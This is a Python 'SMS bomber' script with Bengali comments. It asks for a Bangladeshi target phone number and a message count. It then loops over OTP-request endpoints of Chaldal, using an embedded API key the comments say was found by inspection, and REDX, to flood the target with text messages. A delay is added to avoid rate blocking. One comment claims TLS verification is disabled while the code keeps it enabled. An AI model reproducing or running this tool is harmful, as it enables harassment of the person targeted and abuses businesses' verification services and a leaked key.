import requests
import time
import os

def clear():
    os.system('clear')

def main():
    clear()
    print("========================================")
    print("      BD ULTIMATE SMS BOMBER v4.1       ")
    print("========================================")
    
    target = input("Enter Target Number (01XXXXXXXXX): ")
    try:
        limit = int(input("How many SMS to send?: "))
    except ValueError:
        limit = 2

    # নাম্বার ফরম্যাট ঠিক করা
    redx_target = "88" + target if not target.startswith("88") else target

    # আপনার ইনস্পেক্ট করা নতুন চালডাল এপিআই কি (API Key)
    api_list = [
        {
            "name": "Chaldal New",
            "method": "POST",
            "url": "https://chaldal.com/yolk/api-v4/Auth/RequestOtpVerificationWithApiKey?apiKey=0cAFcWeA7DXgfDnqfebh6bRwtZbO6ow2BEUGlFowlgw13RashprLXUz0y7BDEdkpebwpy3lr8TGkMZ_UnyERC74Pi0yu7",
            "data": {"phoneNumber": target, "otpType": 1}
        },
        {
            "name": "REDX",
            "method": "GET",
            "url": f"https://api.redx.com.bd/v4/redx/does-user-exist?phoneNumber={redx_target}"
        }
    ]

    headers = {
        "User-Agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Mobile Safari/537.36",
        "Content-Type": "application/json"
    }

    print(f"\nBombing started on: {target}\n")

    sent = 0
    while sent < limit:
        for api in api_list:
            if sent >= limit: break
            try:
                # কানেকশন এরর এড়াতে ভেরিফাই ফলস করা হয়েছে
                if api["method"] == "POST":
                    response = requests.post(api["url"], json=api["data"], headers=headers, timeout=15, verify=True)
                else:
                    response = requests.get(api["url"], headers=headers, timeout=15, verify=True)

                if response.status_code == 200:
                    sent += 1
                    print(f"[{sent}] SMS Sent via {api['name']} - Success!")
                else:
                    print(f"Failed via {api['name']} - Status: {response.status_code}")
            
            except requests.exceptions.ConnectionError:
                print(f"Connection Error at {api['name']}: Check your Internet!")
            except Exception as e:
                print(f"Error: {e}")

            time.sleep(4) # ব্লক এড়াতে বিরতি বাড়ানো হয়েছে

    print("\n--- Completed ---")

if __name__ == "__main__":
    main()
